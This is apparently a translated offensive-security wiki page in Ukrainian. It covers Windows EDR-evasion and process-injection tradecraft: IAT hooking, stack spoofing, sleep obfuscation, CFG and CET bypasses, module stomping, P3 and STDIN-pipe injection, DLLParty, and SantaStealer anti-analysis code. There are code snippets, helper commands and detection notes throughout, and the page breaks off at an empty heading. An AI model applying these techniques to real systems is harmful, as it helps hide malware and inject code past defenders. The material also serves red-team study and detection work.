> Зверніть увагу: цей метод сам по собі не забезпечує підвищення привілеїв; для нього потрібні права адміністратора.

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>Перехоплення API/IAT і підроблення стека викликів за допомогою PIC (у стилі Crystal Kit)

Червоні команди можуть перенести ухилення під час виконання з імпланта C2 безпосередньо в цільовий модуль, перехопивши його таблицю адрес імпорту (IAT) і скерувавши вибрані API через контрольований зловмисником позиційно-незалежний код (PIC). Це дає змогу застосовувати ухилення не лише до невеликого набору API, який пропонують багато наборів інструментів (наприклад, CreateProcessA), а й поширити такий самий захист на BOF і DLL для постексплуатації.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

Загальний підхід
- Завантажте PIC-блоб разом із цільовим модулем за допомогою рефлективного завантажувача (доданого на початку або як супровідний файл). PIC має бути самодостатнім і позиційно-незалежним.
- Коли завантажується DLL хоста, пройдіться по її IMAGE_IMPORT_DESCRIPTOR і змініть записи IAT для цільових імпортів (наприклад, CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc), щоб вони вказували на легкі обгортки PIC.
- Кожна обгортка PIC виконує ухильні дії, перш ніж передати керування реальній адресі API. Типові ухильні дії:
  - Маскування/зняття маскування пам’яті до та після виклику (наприклад, шифрування ділянок маяка, перехід RWX→RX, зміна назв/дозволів сторінок) із відновленням після виклику.
  - Підроблення стека викликів: створіть нешкідливий стек і перейдіть до цільового API, щоб під час аналізу стека викликів визначалися очікувані кадри.<sup>[[9]](#references)</sup>
- Для сумісності експортуйте інтерфейс, щоб скрипт Aggressor (або еквівалент) міг реєструвати API, які слід перехоплювати для Beacon, BOF і DLL для постексплуатації.

Чому тут використовується перехоплення IAT
- Працює з будь-яким кодом, що використовує перехоплений імпорт, без зміни коду інструмента й без необхідності покладатися на Beacon для проксіювання певних API.
- Охоплює DLL для постексплуатації: перехоплення LoadLibrary* дає змогу перехоплювати завантаження модулів (наприклад, System.Management.Automation.dll, clr.dll) і застосовувати таке саме маскування/ухилення зі стеком до їхніх викликів API.
- Повертає надійне використання команд постексплуатації, що запускають процеси, проти виявлення на основі стека викликів — для цього обгортає CreateProcessA/W.

Схематичний приклад мінімального перехоплення IAT (псевдокод C/C++ для x64)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
Примітки
- Застосуйте зміну після релокацій/ASLR і до першого використання імпорту. Рефлективні завантажувачі, як-от TitanLdr/AceLdr, демонструють перехоплення під час виконання DllMain завантаженого модуля.
- Робіть обгортки невеликими й сумісними з PIC; визначайте справжній API за початковим значенням IAT, збереженим до внесення змін, або за допомогою LdrGetProcedureAddress.
- Для PIC використовуйте переходи RW → RX і не залишайте сторінки доступними для запису й виконання одночасно.

Заглушка для підроблення стека викликів
- Заглушки PIC у стилі Draugr створюють фальшивий ланцюжок викликів (адреси повернення в нешкідливих модулях), а потім переходять до справжнього API.
- Це обходить засоби виявлення, які очікують канонічні стеки від Beacon/BOF під час викликів чутливих API.
- Поєднуйте з техніками обрізання стека/зшивання стека, щоб потрапити в очікувані фрейми до прологу API.

Операційна інтеграція
- Додавайте рефлексивний завантажувач на початок DLL, зібраних із постійного коду, щоб PIC і хуки автоматично ініціалізувалися під час завантаження DLL.
- Використовуйте скрипт Aggressor для реєстрації цільових API, щоб Beacon і BOF непомітно користувалися тим самим шляхом обходу без змін коду.

Зауваження щодо виявлення/DFIR
- Цілісність IAT: записи, що вказують на адреси поза образом (у купі/анонімні); періодична перевірка покажчиків імпорту.
- Аномалії стека: адреси повернення, що не належать завантаженим образам; різкі переходи до PIC поза образом; непослідовний ланцюжок предків RtlUserThreadStart.
- Телеметрія завантажувача: записи в IAT із процесу, рання активність DllMain, що змінює таблиці переходів імпорту, неочікувані області RX, створені під час завантаження.
- Обхід завантаження образів: якщо перехоплюєте LoadLibrary*, відстежуйте підозрілі завантаження збірок автоматизації/CLR, пов’язані з подіями маскування пам’яті.

Пов’язані будівельні блоки та приклади
- Рефлексивні завантажувачі, що виконують виправлення IAT під час завантаження (наприклад, TitanLdr, AceLdr)
- Хуки маскування пам’яті (наприклад, simplehook) і PIC з обрізанням стека (stackcutting)
- Заглушки підміни стека викликів PIC (наприклад, Draugr)


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>Перехоплення IAT під час імпорту + обфускація сну (Crystal Palace/PICO)

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>Хуки IAT під час імпорту через резидентний PICO

Якщо ви керуєте рефлексивним завантажувачем, можна перехоплювати імпорт **під час** `ProcessImports()`, замінивши покажчик `GetProcAddress` завантажувача власним резолвером, який спершу перевіряє хуки:<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- Створіть **резидентний PICO** (постійний об’єкт PIC), який залишатиметься після того, як тимчасовий PIC завантажувача звільнить себе.
- Експортуйте функцію `setup_hooks()`, яка перезаписує резолвер імпорту завантажувача (наприклад, `funcs.GetProcAddress = _GetProcAddress`).
- У `_GetProcAddress` пропускайте імпорти за порядковим номером і використовуйте пошук хуків на основі хешу, наприклад `__resolve_hook(ror13hash(name))`. Якщо хук існує, повертайте його; інакше передавайте керування справжньому `GetProcAddress`.
- Реєструйте цілі хуків під час компонування за допомогою записів Crystal Palace `addhook "MODULE$Func" "hook"`. Хук залишається дійсним, оскільки міститься в резидентному PICO.

Так ви отримуєте **перенаправлення IAT під час імпорту** без виправлення секції коду завантаженої DLL після завантаження.

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>Як примусово додати імпорти, придатні для хуку, коли ціль використовує обхід PEB

Хуки під час імпорту спрацьовують лише тоді, коли функція фактично присутня в IAT цілі. Якщо модуль знаходить API через обхід PEB із хешем (без запису імпорту), примусово додайте справжній імпорт, щоб задіяти шлях `ProcessImports()` завантажувача:

- Замініть пошук експортів за хешем (наприклад, `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`) на пряме посилання, як-от `&WaitForSingleObject`.
- Компілятор створює запис IAT, що дає змогу перехоплювати виклики, коли рефлексивний завантажувач розв’язує імпорти.

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>Обфускація сну/простою в стилі Ekko без патчення `Sleep()`

Замість патчення `Sleep` перехоплюйте **фактичні примітиви очікування/IPC** , які використовує імплант (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`). Для тривалого очікування обгорніть виклик у ланцюжок обфускації в стилі Ekko, який шифрує образ у пам’яті під час простою:<sup>[[31]](#references)[[27]](#references)</sup>

- Використовуйте `CreateTimerQueueTimer`, щоб запланувати послідовність зворотних викликів, які викликають `NtContinue` із підготовленими кадрами `CONTEXT`.
- Типовий ланцюжок (x64): встановити для образу `PAGE_READWRITE` → зашифрувати RC4 через `advapi32!SystemFunction032` увесь відображений образ → виконати блокувальне очікування → розшифрувати RC4 → **відновити дозволи для кожного розділу** , перебравши розділи PE → подати сигнал про завершення.
- `RtlCaptureContext` надає шаблон `CONTEXT`; клонуйте його в кілька кадрів і встановіть регістри (`Rip/Rcx/Rdx/R8/R9`) для виклику кожного кроку.

Практична деталь: повертайте «успіх» для тривалого очікування (наприклад, `WAIT_OBJECT_0`), щоб викликач продовжив роботу, поки образ замасковано. Цей шаблон приховує модуль від сканерів під час простою та дає змогу уникнути класичної сигнатури «патченого `Sleep()`».

Ідеї для виявлення (на основі телеметрії)
- Сплески зворотних викликів `CreateTimerQueueTimer`, що вказують на `NtContinue`.
- Використання `advapi32!SystemFunction032` для великих суцільних буферів розміром з образ.
- Зміна дозволів для великого діапазону за допомогою `VirtualProtect` із подальшим власноручним відновленням дозволів для кожного розділу.

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>Динамічна реєстрація CFG для гаджетів обфускації сну

На цільових системах із CFG перший непрямий перехід до гаджета всередині функції, наприклад `jmp [rbx]` або `jmp rdi`, зазвичай призводить до аварійного завершення процесу з `STATUS_STACK_BUFFER_OVERRUN`, оскільки гаджета немає в метаданих CFG модуля. Щоб ланцюжки в стилі Ekko/Kraken працювали в захищених процесах:<sup>[[30]](#references)</sup>

- Зареєструйте кожну непряму адресу призначення, яку використовує ланцюжок, за допомогою `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` і записів `CFG_CALL_TARGET_VALID`.
- Для адрес усередині завантажених образів (`ntdll`, `kernel32`, `advapi32`) значення `MEMORY_RANGE_ENTRY` має починатися з **базової адреси образу** та охоплювати **повний розмір образу**.
- Для вручну відображених областей/PIC/зміненої початкової точки використовуйте **базову адресу виділеної області** та її розмір.
- Позначайте не лише гаджет диспетчеризації, а й експорти, до яких звертаються опосередковано (`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, системні виклики очікування/подій), а також будь-які виконувані секції під контролем зловмисника, що стануть непрямими цілями.

Це перетворює ланцюжки сну в стилі ROP/JOP із «працює лише в процесах без CFG» на багаторазово використовуваний механізм для `explorer.exe`, браузерів, `svchost.exe` та інших кінцевих пристроїв, скомпільованих із `/guard:cf`.

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>Підміна стека потоків у стані сну, сумісна з CET

Повна заміна `CONTEXT` помітна й може спричинити збої в системах із тіньовим стеком CET, оскільки підроблений `Rip` має й надалі відповідати апаратному тіньовому стеку. Безпечніший шаблон маскування сну:<sup>[[30]](#references)</sup>

- Виберіть інший потік у тому самому процесі та прочитайте межі його стеку в `NT_TIB`/TEB (`StackBase`, `StackLimit`) за допомогою `NtQueryInformationThread`.
- Збережіть справжній TEB/TIB поточного потоку.
- Отримайте реальний контекст потоку під час сну за допомогою `GetThreadContext`.
- Скопіюйте в контекст підміни **лише** справжній `Rip`, залишивши підмінений стан `Rsp`/стека без змін.
- Під час сну скопіюйте `NT_TIB` підміненого потоку в поточний TEB, щоб засоби обходу стека виконували розмотування в межах легітимного діапазону стека.
- Після завершення очікування відновіть початкові TIB і контекст потоку.

Це зберігає вказівник інструкцій, узгоджений із CET, і водночас вводить в оману засоби обходу стека EDR, які покладаються на метадані стека TEB для перевірки розмотування.

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>Альтернатива на основі APC: Kraken Mask

Якщо диспетчеризація через чергу таймерів надто помітна за сигнатурами, ту саму послідовність «сон — шифрування — підміна — відновлення» можна виконати із призупиненого допоміжного потоку за допомогою APC у черзі:<sup>[[27]](#references)</sup>

- Створіть допоміжний потік із `NtTestAlert` як точкою входу.
- Поставте підготовлені кадри `CONTEXT`/APC у чергу за допомогою `NtQueueApcThread` і виконайте їх за допомогою `NtAlertResumeThread`.
- Зберігайте стан ланцюжка в купі, а не в стеку допоміжного потоку, щоб уникнути вичерпання стандартного стека потоку розміром 64 КБ.
- Використовуйте `NtSignalAndWaitForSingleObject`, щоб атомарно подати сигнал події запуску й заблокуватися.
- Призупиніть основний потік перед відновленням TIB/контексту (`NtSuspendThread` → відновлення → `NtResumeThread`), щоб скоротити часове вікно гонки, у якому сканер може застати частково відновлений стек.

Це замінює сигнатуру `CreateTimerQueueTimer` + `NtContinue` на сигнатуру допоміжного потоку/APC, зберігаючи ті самі цілі маскування RC4 і підміни стека.

Додаткові ідеї для виявлення
- Виклик `NtSetInformationVirtualMemory` з `VmCfgCallTargetInformation` незадовго до сну, очікування або диспетчеризації APC.
- Виклики `GetThreadContext`/`SetThreadContext` навколо `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` або `ConnectNamedPipe`.
- Виклик `NtQueryInformationThread`, за яким ідуть прямі записи в межі стека TEB/TIB поточного потоку.
- Ланцюжки `NtQueueApcThread`/`NtAlertResumeThread`, які опосередковано викликають `SystemFunction032`, `VirtualProtect` або допоміжні функції відновлення дозволів секції.
- Багаторазове використання коротких сигнатур гаджетів, як-от `FF 23` (`jmp [rbx]`) або `FF E7` (`jmp rdi`), як точок переходу диспетчеризації всередині підписаних модулів.


## <span class="translation-source-anchor" id="precision-module-stomping"></span>Точкове витіснення коду модуля

Витіснення коду модуля виконує корисне навантаження із секції **`.text` DLL, уже відображеної в цільовому процесі** , замість виділення очевидної приватної виконуваної пам’яті або завантаження нової одноразової DLL. Ціллю перезапису має бути **завантажений образ, прив’язаний до дискового файла** , у кодовій області якого можна розмістити корисне навантаження, не пошкодивши шляхи виконання коду, які ще потрібні процесу.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>Надійний вибір цілі

Наївне витіснення коду зі звичних модулів, як-от `uxtheme.dll` або `comctl32.dll`, ненадійне: DLL може бути не завантажена у віддалений процес, а надто мала область коду призведе до аварійного завершення процесу. Надійніший робочий процес:

1. Перелічіть модулі цільового процесу й сформуйте **список включення лише з назв** уже завантажених DLL.
2. Спочатку створіть корисне навантаження й зафіксуйте його **точний розмір у байтах**.
3. Проскануйте потенційні DLL на диску й порівняйте **`.text` `Misc_VirtualSize`** секції PE з розміром корисного навантаження. Це важливіше за розмір файлу, оскільки відображає розмір виконуваної секції **після відображення в пам’яті**.
4. Розберіть **таблицю адрес експорту (EAT)** і виберіть RVA експортованої функції як початкове зміщення для перезапису.
5. Оцініть **масштаб побічних наслідків**: якщо корисне навантаження перевищить межу вибраної функції, воно перезапише сусідні експорти, розташовані після неї в пам’яті.

Типові допоміжні засоби для розвідки й вибору, що трапляються на практиці:

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

Практичні примітки
- Віддавайте перевагу DLL, які **вже завантажені** у віддалений процес, щоб уникнути телеметрії від `LoadLibrary`/неочікуваного завантаження образів.
- Віддавайте перевагу експортованим функціям, які цільова програма виконує рідко, інакше звичайні шляхи виконання можуть звернутися до перезаписаних байтів до або після створення потоку.
- Для великих імплантів часто потрібно замінити вбудовування шелл-коду як рядкового літерала на **масив байтів/ініціалізатор у фігурних дужках** , щоб увесь буфер було правильно представлено у вихідному коді інжектора.

Ідеї для виявлення
- Віддалений запис у **виконувані сторінки, відображені з образу** (`MEM_IMAGE`, `PAGE_EXECUTE*`) замість типовіших приватних областей пам’яті RWX/RX.
- Точки входу експорту, байти яких у пам’яті більше не відповідають файлу-джерелу на диску.
- Віддалені потоки або перемикання контексту, які починають виконання всередині експорту легітимної DLL, перші байти якого нещодавно змінено.
- Підозрілі послідовності `VirtualProtect(Ex)` / `WriteProcessMemory` щодо сторінок `.text` DLL, за якими створюється потік.

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>Отруєння параметрів процесу (P3)

Отруєння параметрів процесу (P3) — це техніка **ін’єкції в процес / обходу EDR** , яка дає змогу уникнути класичного шляху віддаленого запису (`VirtualAllocEx` + `WriteProcessMemory`). Замість копіювання байтів у вже запущений цільовий процес, вона використовує той факт, що Windows **копіює вибрані параметри запуску `CreateProcessW` у дочірній процес** і зберігає їх у `PEB->ProcessParameters` (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>Носії даних, які можна отруїти й які копіює `CreateProcessW`

Корисні носії даних:

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment` (з `CREATE_UNICODE_ENVIRONMENT`) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

Практичні обмеження носіїв даних:

- Для `CreateProcessW` `lpCommandLine` має вказувати на **доступну для запису пам’ять** ; довжина обмежена **32 767 символами Unicode** , включно з нульовим термінатором.
- `lpEnvironment` має бути блоком середовища Unicode, що складається з послідовних рядків `NAME=VALUE\0` і завершується додатковим `\0`.
- `lpReserved` офіційно зарезервовано, тому зіставлення `ShellInfo` слід вважати деталлю реалізації, а не стабільним задокументованим контрактом.

Це перетворює звичайне створення процесу на **примітив передавання корисного навантаження**. Оператор створює дочірній процес із контрольованими зловмисником даними запуску, а Windows виконує копіювання між процесами.

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>Потік віддаленого пошуку без API віддаленого запису

Після створення дочірнього процесу знайдіть скопійований буфер за допомогою примітивів із доступом **лише для читання** :

1. `NtQueryInformationProcess(ProcessBasicInformation)` → отримайте `PROCESS_BASIC_INFORMATION.PebBaseAddress`
2. Прочитайте віддалений `PEB`
3. Перейдіть за `PEB.ProcessParameters`
4. Прочитайте `RTL_USER_PROCESS_PARAMETERS`
5. Використайте вибраний покажчик:
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

Мінімальний алгоритм:

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>Виконання скопійованого буфера параметрів

Скопійована область параметрів зазвичай має права `RW`, а не виконання. Поширений ланцюжок P3 такий:

1. Створіть процес звичайним способом (не призупиняючи його)
2. Зробіть вибрану сторінку параметрів виконуваною за допомогою `NtProtectVirtualMemory` / `VirtualProtectEx`
3. Повторно використайте дескриптор основного потоку, який уже повернуто в `PROCESS_INFORMATION`
4. Перенаправте виконання за допомогою `NtSetContextThread` (`CONTEXT_CONTROL`, перезапишіть `RIP`)

На відміну від класичних сценаріїв перехоплення потоку, для цього **не потрібні** `SuspendThread` / `ResumeThread`; контекст можна змінити безпосередньо через повернутий дескриптор основного потоку.

Це дає змогу уникнути кількох API, які часто відстежуються під час ін’єкції:

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- часто також `SuspendThread` / `ResumeThread`

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>Обмеження нульових байтів і поетапний шеллкод

Усі три носії — це **рядкові або подібні до рядків дані**, тому необроблене корисне навантаження, що містить `0x00`, обрізається під час передавання. Практичний обхідний шлях — це **перший етап без нульових байтів** , який відновлює константи під час виконання, а потім завантажує довільний другий етап.

Простий шаблон — синтез констант на основі XOR:

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

Завдяки цьому перший етап може формувати рядки у стеку, аргументи API, шляхи до DLL або завантажувач шеллкоду другого етапу без вбудовування нульових байтів у передаваний параметр.

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>Виклики API зі стека на першому етапі

Коли першому етапу потрібно викликати API, наприклад `LoadLibraryA`, він може:

- помістити рядок/буфер у стек цільового процесу
- зарезервувати **32-байтову тіньову область x64**
- задати `RCX`, `RDX`, `R8`, `R9` константами або вказівниками відносно `RSP`
- перед викликом вирівняти `RSP` за **16 байтами**

Потім другий етап можна скопіювати зі стека до області пам’яті `PAGE_READWRITE`, змінити її захист на `PAGE_EXECUTE_READ` за допомогою `VirtualProtect` і передати їй керування, уникаючи безпосереднього виділення пам’яті RWX.

### <span class="translation-source-anchor" id="detection-ideas"></span>Ідеї для виявлення

Перспективні ознаки для пошуку, на які вказують автори:

- `VirtualProtectEx` / `NtProtectVirtualMemory`, що надають **сторінкам параметрів процесу право на виконання**
- за цією зміною захисту йде виклик `SetThreadContext` / `NtSetContextThread`
- віддалене зчитування `PEB`, а потім `RTL_USER_PROCESS_PARAMETERS`
- незвично довгі значення або значення з високою ентропією в `lpCommandLine`, `lpEnvironment` чи `STARTUPINFO.lpReserved` під час створення процесу

### <span class="translation-source-anchor" id="notes"></span>Примітки

- P3 — це **трюк для передавання даних між процесами**, а не самостійний повноцінний механізм виконання: скопійованому параметру все ще потрібно надати право на виконання та спрямувати виконання до нього.
- Автори розглядали `RtlCreateProcessReflection` / Dirty Vanity, але відкинули цей варіант, оскільки він усередині викликає підозрілі примітиви, як-от `NtWriteVirtualMemory` і `NtCreateThreadEx`.

Про доставлення корисного навантаження в **наявний** процес Windows через описи потоків із подальшим перехопленням адреси повернення потоку, що очікує, див. [Виклик через ім’я потоку та перехоплення потоку, що очікує](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>Ін’єкція через канал STDIN консолі

Інтерактивний дочірній консольний процес також можна використати як **механізм передавання корисного навантаження**. Ін’єктор перенаправляє стандартний ввід дочірнього процесу в канал і надсилає маркер, а за ним — шелл-код. Після того як консольна програма зчитує дані у власну приватну пам’ять, ін’єктор знаходить цей буфер, надає йому право на виконання та перенаправляє до нього дочірній потік. Це дає змогу уникнути `VirtualAllocEx` і `WriteProcessMemory`, але все одно йдеться про ін’єкцію в процес, а не про універсальний обхід EDR.<sup>[[41]](#references)</sup>

Попри опис як «іменованого каналу», у довідковій реалізації викликається `CreatePipe`, яка створює **анонімний канал**. Windows реалізує анонімні канали за допомогою внутрішніх об’єктів каналів з унікальними іменами, однак PoC не задає шлях `\\.\pipe\<name>` і не викликає `CreateNamedPipe`. Вона створює успадковувані дескриптори зі стандартним дескриптором безпеки, поміщає дескриптор читання в `STARTUPINFO.hStdInput`, задає `STARTF_USESTDHANDLES` і запускає новий дочірній процес із дозволеним успадкуванням дескрипторів. Тому цей PoC запускає наданий виконуваний файл консолі; він не під’єднує свій канал до наявного процесу.<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>Довідковий алгоритм роботи

Реалізація використовує такий ланцюжок:<sup>[[41]](#references)</sup>

1. Створіть пари анонімних каналів для `STDIN` і `STDOUT` дочірнього процесу. Вимкніть успадкування для двох дескрипторів на боці батьківського процесу й закрийте дублікати дескрипторів дочірнього процесу в батьківському після створення процесу.
2. Запустіть інтерактивний виконуваний файл, наприклад `netsh.exe` або `nslookup.exe`, із прапорцем `CREATE_NEW_CONSOLE`. Дочірній процес успадковує перенаправлені стандартні дескриптори.
3. Надішліть увесь двійковий масив `rawData` за допомогою `WriteFile` через дескриптор `STDIN` на боці батьківського процесу. Консольна програма обробляє байти й залишає їхню копію в одній зі своїх приватних зафіксованих областей пам’яті.
4. Перегляньте адресний простір дочірнього процесу за допомогою `VirtualQueryEx`, прочитайте відповідні області `MEM_PRIVATE` за допомогою `ReadProcessMemory` і знайдіть маркер на початку `rawData`.
5. Змініть права доступу до знайденого буфера на `PAGE_EXECUTE_READWRITE` за допомогою `VirtualProtectEx`.
6. Знайдіть основний потік, призупиніть його, задайте `RIP` значення `found_address + 0x19` за допомогою `NtSetContextThread`, а потім відновіть його роботу.

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

Надана реалізація призначена лише для x64: вона змінює `CONTEXT.Rip`, а вбудоване корисне навантаження є x64-шеллкодом. `rawData` починається з 25-байтового маркера, тому виконувані байти починаються зі зміщення `0x19` у шістнадцятковому форматі. Замінюючи корисне навантаження, збережіть цю структуру або одночасно оновіть маркер, вектор пошуку, розмір масиву й зміщення виконання. У коментарях до вихідного коду також зазначено `0x0A`, `0x0D` і `0x1A` як неприпустимі символи. Цей алгоритм не змінює токен або привілеї дочірнього процесу.<sup>[[41]](#references)</sup>

Приклади невеликих нативних допоміжних програм і шаблонів компіляції корисного навантаження див. у розділі [Корисні навантаження Windows на C](windows-local-privilege-escalation/windows-c-payloads.md).

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>Ін’єкція DLL через зворотний виклик пулу потоків без шеллкоду (DLLParty)

DLLParty адаптує ін’єкцію в пул потоків у стилі PoolParty, щоб змусити наявний робочий потік цільового процесу викликати `LoadLibraryA`, а не виконувати ін’єктовану заглушку зворотного виклику. Механізм диспетчеризації — це завершення `TP_DIRECT`, поставлене в чергу порту завершення вводу-виводу пулу цільового процесу. Цей метод не обходить дозволи процесу: PoC викликає `OpenProcess(PROCESS_ALL_ACCESS)` і потребує доступної для читання та запису пам’яті цільового процесу, а також дескрипторів фабрики робочих потоків і порту завершення, які можна дублювати.<sup>[[46]](#references)[[47]](#references)</sup>

У Windows x64 робочий потік передає в `RCX` покажчик на `TP_CALLBACK_INSTANCE`, розміщений у стеку; це перший аргумент зворотного виклику. `LoadLibraryA` інтерпретує цей самий покажчик як `LPCSTR`. У перевіреному сценарії `TppWorkerThread` формує покажчик за адресою `RSP+0x178`, тоді як перший звичайний запис у цей об’єкт виконується за адресою `RSP+0x1d0`. Тому шлях до DLL із завершальним нульовим символом, що вміщується в цей префікс завдовжки 0x58 байтів, може розташовуватися на початку екземпляра, не перезаписуючись до диспетчеризації. Це спостереження стосується конкретної збірки й не є документованою гарантією ABI Windows.<sup>[[46]](#references)[[47]](#references)</sup>

Довідковий алгоритм роботи:<sup>[[46]](#references)[[47]](#references)</sup>

1. Перелічіть дескриптори цільового процесу за допомогою `NtQuerySystemInformation(SystemHandleInformation)` і визначте `TpWorkerFactory`, запитавши типи об’єктів. Дублюйте дескриптор фабрики робочих потоків і запитайте `WorkerFactoryBasicInformation`; `StartParameter` вказує на віддалений `TP_POOL`. Пропускайте фабрики, у яких `TotalWorkerCount == 0`.
2. Прочитайте `TP_POOL.CompletionPort` і пройдіться приватним списком робочих потоків пулу. У перевіреній збірці Windows 10 19045 x64 (`ntdll.dll 10.0.19041.4842`) його голова розташована за адресою `pool+0x60`; кожне посилання — за адресою `worker+0x10`, тож слот екземпляра зворотного виклику за адресою `worker+0x38` дорівнює `link+0x28`. PoC перевіряє вирівнювання вказівників, взаємність посилань, належність пулу, ненульові ідентифікатори потоків, повторювані вузли та стабільність голови списку.
3. Запишіть шлях до DLL у **кожен** відновлений слот робочого потоку, оскільки поставлене в чергу завершення може бути оброблене будь-яким потоком. Розмістіть `TP_DIRECT` із `Callback = LoadLibraryA` у доступній для запису пам’яті цільового процесу. PoC використовує `last_slot-0x500` у стеку робочого потоку замість `VirtualAllocEx`; це експериментальне зміщення, яке не повинно збігатися з активними даними стека.
4. Дублюйте дескриптор порту завершення цільового процесу й викличте `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)`. Адреса віддаленого `TP_DIRECT` є ключем завершення. Тоді наявний робочий потік викликає `LoadLibraryA` з перезаписаним вказівником екземпляра зворотного виклику та завантажує DLL, уже доступну цільовому процесу.

PoC приймає PID цільового процесу (`DLLParty.exe <target_pid>`) і використовує жорстко заданий шлях до DLL у `DLLParty.cpp`; перед збиранням x64-виконуваного файла вкажіть шлях, доступний цільовому процесу. Також як віддалений зворотний виклик використовується адреса `LoadLibraryA` у власному процесі, тож передбачається, що ця адреса чинна й у цільовому процесі. Код не перевіряє довжину шляху щодо префікса розміром 0x58 байтів і не перевіряє, чи знайшов обхід робочих потоків слот, перш ніж індексувати останній елемент. Повторно перевірте приватні зміщення, структуру стека та доступний для запису простір для цільової збірки. Відмова від `CreateRemoteThreadEx`, шелкоду та `VirtualAllocEx` не усуває запису між процесами чи телеметрії завантаження DLL.<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>Тактики SantaStealer для безфайлового ухилення від виявлення та викрадення облікових даних

SantaStealer (також відомий як BluelineStealer) демонструє, як сучасні викрадачі інформації поєднують обхід антивірусного захисту, протидію аналізу та доступ до облікових даних в одному робочому процесі.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>Перевірка розкладки клавіатури й затримка в пісочниці

- Прапорець конфігурації (`anti_cis`) перелічує встановлені розкладки клавіатури за допомогою `GetKeyboardLayoutList`. Якщо знайдено кириличну розкладку, зразок створює порожній маркер `CIS` і завершує роботу до запуску модулів викрадення, гарантуючи, що він не активується в регіонах, які виключає, але залишаючи артефакт для пошуку.

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>Багаторівнева логіка `check_antivm`

- Варіант A проходить списком процесів, обчислює для кожного імені хеш за допомогою спеціальної ковзної контрольної суми й порівнює результат із вбудованими списками блокування для налагоджувачів і пісочниць; потім повторює обчислення контрольної суми для імені комп’ютера й перевіряє робочі каталоги, як-от `C:\analysis`.
- Варіант B перевіряє властивості системи (мінімальну кількість процесів, нещодавній час роботи), викликає `OpenServiceA("VBoxGuest")`, щоб виявити доповнення VirtualBox, і перевіряє час виконання навколо затримок, шукаючи покрокове виконання. Будь-яка знахідка перериває роботу до запуску модулів.

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>Безфайловий допоміжний модуль і подвійне рефлексивне завантаження ChaCha20

